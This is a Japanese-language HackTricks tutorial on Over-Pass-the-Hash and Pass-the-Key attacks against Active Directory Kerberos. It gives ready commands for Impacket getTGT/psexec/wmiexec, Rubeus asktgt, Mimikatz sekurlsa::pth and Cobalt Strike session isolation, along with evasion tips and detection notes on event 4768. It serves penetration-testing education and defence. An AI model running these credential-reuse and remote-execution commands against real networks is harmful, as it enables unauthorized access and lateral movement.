# Over Pass the Hash／Pass the Key

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="overpass-the-hashpass-the-key-ptk"></span>ハッシュをオーバーパスする／キーをパスする（PTK）

**ハッシュをオーバーパスする／キーをパスする（PTK）** 攻撃は、従来のNTLMプロトコルが制限され、Kerberos認証が優先される環境を想定したものです。この攻撃では、ユーザーのNTLMハッシュまたはAESキーを利用してKerberosチケットを要求し、ネットワーク内のリソースへの不正アクセスを可能にします。

厳密には：

- **Over-Pass-the-Hash**は通常、**NTハッシュ**を**RC4-HMAC** Kerberosキー経由でKerberos TGTに変換することを意味します。
- **Pass-the-Key**はより一般的な方法で、**AES128/AES256**などのKerberosキーをすでに入手しており、それを使ってTGTを直接要求します。

この違いは、セキュリティ強化された環境では重要です。**RC4が無効化**されている、またはKDCで使用されなくなっている場合、**NTハッシュだけでは不十分**で、**AESキー**（またはキーを導出するための平文パスワード）が必要です。

この攻撃を実行するには、まず標的ユーザーアカウントのNTLMハッシュまたはパスワードを取得します。この情報を確保すると、そのアカウントのTicket Granting Ticket（TGT）を取得でき、攻撃者はそのユーザーに権限のあるサービスやマシンにアクセスできます。

次のコマンドで処理を開始できます。<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

AES256が必要な場合は、`-aesKey [AES key]`オプションを使用できます。<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py`は`-service <SPN>`を使って**AS-REQ経由でサービスチケットを直接要求する**こともできます。追加のTGS-REQなしで特定のSPNのチケットを取得したい場合に便利です。

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

さらに、取得したチケットは`smbexec.py`や`wmiexec.py`など、さまざまなツールで使用でき、攻撃の範囲を広げられます。

_PyAsn1Error_ や _KDCが名前を見つけられない_ などの問題は、通常、Impacketライブラリを更新するか、IPアドレスの代わりにホスト名を使用することで解決し、Kerberos KDCとの互換性を確保できます。

Rubeus.exeを使った別のコマンド例は、この手法の別の側面を示しています。<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

この方法は**Pass the Key**のアプローチに似ていますが、チケットを直接乗っ取り、認証に使用することに重点を置いています。実際には：

- `Rubeus asktgt`は**Kerberosの生のAS-REQ/AS-REP**を自ら送信するため、`/luid`で別のログオンセッションを対象にする場合や、`/createnetonly`で新しいセッションを作成する場合を除き、管理者権限は**不要**です。<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth`はログオンセッションに認証情報をパッチするため、**LSASSに触れます**。通常、これにはローカル管理者権限または`SYSTEM`が必要で、EDRから見た場合もより目立ちます。

Mimikatzの使用例：

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

運用上のセキュリティに配慮してAES256を使用するには、次のコマンドを実行します。

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec`が関係するのは、Rubeusが生成するトラフィックがWindows標準のKerberosトラフィックとわずかに異なるためです。また、`/opsec`は**AES256**トラフィックを対象としています。RC4で使用する場合は通常`/force`が必要ですが、**現代のドメインではRC4自体が強い検出シグナル**となるため、それでは目的の大部分が損なわれます。

## <span class="translation-source-anchor" id="detection-notes"></span>検出に関する注意点

TGT要求ごとに、DC上で**イベント`4768`** が生成されます。現在のWindowsビルドでは、このイベントには古い解説で触れられているよりも有用なフィールドが含まれています。

- `TicketEncryptionType`は、発行されたTGTに使用された暗号化タイプを示します。一般的な値は、**RC4-HMAC**では`0x17`、**AES128**では`0x11`、**AES256**では`0x12`です。<sup>[[3]](#references)</sup>
- 更新されたイベントでは、`SessionKeyEncryptionType`、`PreAuthEncryptionType`、およびクライアントが通知した暗号化タイプも確認できます。これにより、**実際のRC4依存**と、紛らわしいレガシーの既定値を区別しやすくなります。
- 最新の環境で`0x17`が見られる場合、アカウント、ホスト、またはKDCのフォールバック経路で依然としてRC4が許可されている可能性が高く、そのためNTハッシュベースのOver-Pass-the-Hashが通りやすいことを示す手がかりになります。

Microsoftは、2022年11月のKerberos強化更新以降、既定でRC4を使用する動作を段階的に縮小してきました。現在公開されているガイダンスでは、**2026年第2四半期末までに、AD DCの既定の暗号化タイプとして想定されるRC4を削除する**よう推奨しています。攻撃者の観点からは、**AESを使ったPass-the-Key**がますます確実な手段となる一方、従来型の**NTハッシュのみを使うOpTH**は、セキュリティ強化された環境で失敗する頻度がさらに高まるということです。<sup>[[3]](#references)</sup>

Kerberosの暗号化タイプと関連するチケット処理の動作について詳しくは、以下を参照してください。

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>よりステルス性の高い方法

> [!WARNING]
> 各ログオンセッションで同時に有効にできるTGTは1つだけなので、注意してください。

1. Cobalt Strikeの **`make_token`** を使って、新しいログオンセッションを作成します。
2. 次に、既存のセッションに影響を与えずに、新しいログオンセッション用のTGTをRubeusで生成します。

Rubeus自体を使って、使い捨ての**ログオンタイプ9**セッションを作成することでも、同様に分離できます。

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

これにより、現在のセッションのTGTを上書きせずに済み、通常は既存のログオンセッションにチケットをインポートするより安全です。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Tarlogic - Kerberos (II): Kerberosを攻撃する方法](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus（GitHubリポジトリ）](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - KerberosでのRC4使用の検出と修正](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

